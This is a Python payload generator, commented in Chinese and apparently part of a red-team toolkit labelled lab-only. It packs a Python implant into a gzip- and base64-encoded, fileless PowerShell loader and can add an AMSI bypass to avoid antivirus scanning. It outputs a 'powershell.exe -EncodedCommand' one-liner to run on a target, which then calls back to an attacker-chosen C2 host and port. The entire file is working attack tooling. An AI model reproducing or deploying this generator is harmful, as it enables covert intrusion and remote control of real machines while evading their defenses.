#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
進階 Payload 生成器。

此工具會將 Python 植入物 (`advanced_implant.py`) 進行壓縮和編碼，
然後將其嵌入到一個 PowerShell Loader 範本中，以生成一個 "無檔案" 的
PowerShell Payload (`.ps1`)。
"""

import argparse
import base64
import gzip
import sys
from pathlib import Path

# 確保專案根目錄在 path（腳本位於 lab_only/standalone/）
_ROOT = Path(__file__).resolve().parent.parent.parent
if str(_ROOT) not in sys.path:
    sys.path.insert(0, str(_ROOT))

from crto_red_team_assistant import Evasion

def generate_payload(lhost: str, lport: int, interval: int, jitter: float, out_file: str, amsi_bypass: bool):
    """
    生成一个经过编码的 PowerShell one-liner payload，可选择性地包含 AMSI bypass。
    """
    try:
        implant_path = Path(__file__).parent / "advanced_implant.py"
        implant_code = implant_path.read_text(encoding="utf-8")
        print("[*] 正在讀取植入物原始碼從:", implant_path)

        # 将参数插入到 Python 脚本的 argparse 默认值中
        # 这是一种不太优雅但有效的方法，避免了将参数传递给 python -c
        implant_code = implant_code.replace("default='127.0.0.1'", f"default='{lhost}'")
        implant_code = implant_code.replace("default=4444", f"default={lport}")
        implant_code = implant_code.replace("default=60", f"default={interval}")
        implant_code = implant_code.replace("default=0.5", f"default={jitter}")
        
        print("[*] 正在使用 Gzip 压缩原始碼...")
        compressed_code = gzip.compress(implant_code.encode("utf-8"))
        
        print("[*] 正在进行 Base64 编码...")
        b64_code = base64.b64encode(compressed_code).decode("utf-8")

        print("[*] 正在生成 PowerShell Loader...")
        
        ps_script_parts = []

        # --- [新功能] 添加 AMSI Bypass ---
        if amsi_bypass:
            print("[*] 正在添加 AMSI Bypass...")
            evasion = Evasion()
            amsi_bypass_code = evasion.get_amsi_bypass_powershell()
            ps_script_parts.append(amsi_bypass_code)
        
        # --- 添加植入物加载逻辑 ---
        python_loader_code = f"""
$b64 = "{b64_code}";
$bytes = [System.Convert]::FromBase64String($b64);
$ms = New-Object System.IO.MemoryStream(,$bytes);
$gs = New-Object System.IO.Compression.GzipStream($ms, [System.IO.Compression.CompressionMode]::Decompress);
$sr = New-Object System.IO.StreamReader($gs);
$code = $sr.ReadToEnd();
python -c $code;
"""
        ps_script_parts.append(python_loader_code)
        
        # 组合最终的 PowerShell 脚本
        final_ps_script = "; ".join(ps_script_parts)

        # 为了 -EncodedCommand，我们需要将 UTF-16LE 编码的脚本进行 Base64 编码
        print("[*] 正在对 PowerShell 脚本进行 Base64 编码 (UTF-16LE)...")
        encoded_ps_command = base64.b64encode(final_ps_script.encode('utf-16-le')).decode()

        final_command = f"powershell.exe -EncodedCommand {encoded_ps_command}"

        # 决定是写入文件还是打印到控制台
        if out_file:
            Path(out_file).write_text(final_command, encoding="utf-8")
            print("\n[+] PowerShell Encoded Payload 已成功生成！")
            print(f"   - 檔案: {out_file}")
            print(f"   - 在目标上执行 '{out_file}' 的内容来部署。")
        else:
            print("\n[+] PowerShell Encoded Payload 已成功生成！")
            print("[*] 在目标上执行以下命令来部署:")
            print("-" * 70)
            print(final_command)
            print("-" * 70)

    except FileNotFoundError:
        print("[-] 错误: 'advanced_implant.py' 未找到。请确保它与 payload_generator.py 在 lab_only/standalone/ 同一目录下。")
    except Exception as e:
        print(f"[-] 生成 payload 时发生错误: {e}")

def main():
    parser = argparse.ArgumentParser(
        description="高级 PowerShell Payload 生成器",
        formatter_class=argparse.RawTextHelpFormatter
    )
    parser.add_argument("--lhost", required=True, help="C2 服务器的 IP 地址 (LHOST)。")
    parser.add_argument("--lport", required=True, type=int, help="C2 服务器的端口 (LPORT)。")
    parser.add_argument("--interval", type=int, default=60, help="植入物回连间隔 (秒)。")
    parser.add_argument("--jitter", type=float, default=0.5, help="回连抖动因子 (0.0 到 1.0)。")
    parser.add_argument(
        "--out", 
        dest="out_file",
        default=None,
        help="输出文件名。如果未指定，则将 payload 直接打印到控制台。\n示例: --out encoded_payload.txt"
    )
    parser.add_argument(
        "--amsi-bypass", 
        action="store_true", 
        help="在 payload 中包含一个 AMSI bypass。"
    )

    args = parser.parse_args()

    generate_payload(args.lhost, args.lport, args.interval, args.jitter, args.out_file, args.amsi_bypass)

if __name__ == "__main__":
    main()

